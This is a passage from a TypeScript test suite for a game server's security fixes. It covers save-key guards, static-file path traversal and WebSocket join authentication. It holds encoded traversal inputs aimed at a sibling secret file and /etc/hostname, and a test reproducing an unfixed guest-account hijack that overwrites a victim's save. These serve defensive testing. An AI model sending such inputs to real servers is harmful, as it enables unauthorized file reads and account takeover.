    for (const k of ['afCardAssign', 'afPlayerIdx', 'afSpawnCount', 'afSaveVersion', 'afLastGameDay', 'afDayAnchor', 'afPersonaDrift']) {
      const [bucket, name] = M.state.bucketOf(k);
      expect(bucket).toBe('global');
      const v = G.guardSaveKey(name, bucket, { val: { victim: 99 } }, { val: {} });
      expect(v.allow, `${name} 是服务端权威全局态，客户端不得写`).toBe(false);
    }
    // 对照：原版客户端的本地设置仍可写
    expect(G.guardSaveKey('audioData', 'global', { vol: 0.5 }, {}).allow).toBe(true);
    expect(G.guardSaveKey('gameData', 'global', { version: 1 }, {}).allow).toBe(true);
  });
});

// ============================================================
// 组 7：静态服务路径穿越
// ============================================================
describe('静态文件服务（serveStatic）', () => {
  it('㉝ %2e%2e 前缀绕过被拦（已修复：resolve + root+sep 边界判定）', async () => {
    const www = path.join(TMP, 'www-prefix');
    const clientRoot = path.join(www, 'public');
    const sibling = path.join(www, 'public-secret');
    fs.mkdirSync(clientRoot, { recursive: true });
    fs.mkdirSync(sibling, { recursive: true });
    fs.writeFileSync(path.join(sibling, 'secret.txt'), 'SIBLING-SECRET');

    const h = makeHarness({ clientRoot });
    // URL 解析会归一化 %2e%2e，但 serveStatic 用的是原始 req.url
    const r = await call(handlerOf(h), '/%2e%2e/public-secret/secret.txt');
    expect(r.status, 'startsWith 前缀命中兄弟目录是错的，必须按目录分隔符边界判定').toBe(404);
    expect(r.body).not.toContain('SIBLING-SECRET');
    // 对照：clientRoot 内的正常文件仍可访问
    fs.writeFileSync(path.join(clientRoot, 'index.html'), 'OK-INDEX');
    const ok = await call(handlerOf(h), '/');
    expect(ok.status).toBe(200);
    expect(ok.body).toBe('OK-INDEX');
  });

  it('㉞ 对照：穿到 clientRoot 之前的深层路径被前缀校验拦住（404）', async () => {
    const www = path.join(TMP, 'www-deep');
    const clientRoot = path.join(www, 'public');
    fs.mkdirSync(clientRoot, { recursive: true });
    const h = makeHarness({ clientRoot });
    const r = await call(handlerOf(h), '/%2e%2e/%2e%2e/%2e%2e/etc/hostname');
    expect(r.status).toBe(404);
  });

  it('㉟ 畸形百分号编码返回 400，不再抛 URIError 挂起连接（已修复）', async () => {
    const h = makeHarness();
    const r = await call(handlerOf(h), '/%zz');
    expect(r.err, 'handler 不得再把 URIError 抛出 async 边界').toBeFalsy();
    expect(r.status, '必须回一个明确状态码，而不是让连接挂到超时').toBe(400);
  });
});

// ============================================================
// 组 8：游戏通道 /ws 的 join 鉴权
// ============================================================
interface MockWSRec { t?: string; [k: string]: unknown }

class MockWS {
  readyState = 1;
  sent: MockWSRec[] = [];
  closed: { code?: number; reason?: string } | null = null;
  private handlers: Record<string, Array<(arg: never) => void>> = {};
  on(ev: string, cb: (arg: never) => void): void { (this.handlers[ev] ||= []).push(cb); }
  send(s: string): void { this.sent.push(JSON.parse(s) as MockWSRec); }
  close(code?: number, reason?: string): void { this.readyState = 3; this.closed = { code, reason }; }
  terminate(): void { this.readyState = 3; }
  emitMsg(obj: unknown): void { for (const cb of this.handlers.message ?? []) (cb as (a: unknown) => void)(JSON.stringify(obj)); }
  emitClose(): void { for (const cb of this.handlers.close ?? []) (cb as () => void)(); }
}

function gameConn(h: Harness, ws: MockWS): void {
  M.ws.gameConn(h.app as never, ws as never, new URL('http://127.0.0.1:8080/ws'));
}

describe('游戏通道 /ws 的 join 鉴权', () => {
  it('㊱ 注册账号带错 token → join_deny 并 4001 断开', () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'wsuser');
    const ws = new MockWS();
    gameConn(h, ws);
    ws.emitMsg({ t: 'join', uid: acc.uid, nick: 'x', token: 'deadbeef' });
    expect(ws.sent.some((m) => m.t === 'join_deny')).toBe(true);
    expect(ws.closed?.code).toBe(4001);
    expect(h.state.online.has(acc.uid)).toBe(false);
  });

  it('㊲【BUG】未注册 uid（游客）完全免鉴权：任何人都能顶他人游客号并改其存档', () => {
    const h = makeHarness();
    const victimWs = new MockWS();
    gameConn(h, victimWs);
    victimWs.emitMsg({ t: 'join', uid: 'g900001', nick: '受害者' });
    expect(victimWs.sent.find((m) => m.t === 'welcome')).toBeTruthy();

    const attacker = new MockWS();
    gameConn(h, attacker);
    // 无 token、不校验来源：uid 是客户端随便填的
    attacker.emitMsg({ t: 'join', uid: 'g900001', nick: '攻击者' });
    expect(attacker.sent.some((m) => m.t === 'join_deny'), '游客 uid 不复核任何凭证').toBe(false);
    expect(victimWs.sent.some((m) => m.t === 'kicked'), '真玩家被踢').toBe(true);
    expect(h.state.online.get('g900001')?.nick).toBe('攻击者');

    // 顶号后直接写受害者存档
    attacker.emitMsg({ t: 'save', kv: [['playerData', JSON.stringify({ nickName: 'owned' })]] });
    const pd = h.state.playersDb.get('g900001')?.get('playerData') as { nickName?: string } | undefined;
    expect(pd?.nickName).toBe('owned');

    // 被顶掉的旧连接写操作失效（这一层是好的）
    victimWs.emitMsg({ t: 'save', kv: [['playerData', JSON.stringify({ nickName: 'restored' })]] });
    expect((h.state.playersDb.get('g900001')?.get('playerData') as { nickName?: string }).nickName).toBe('owned');
  });
});
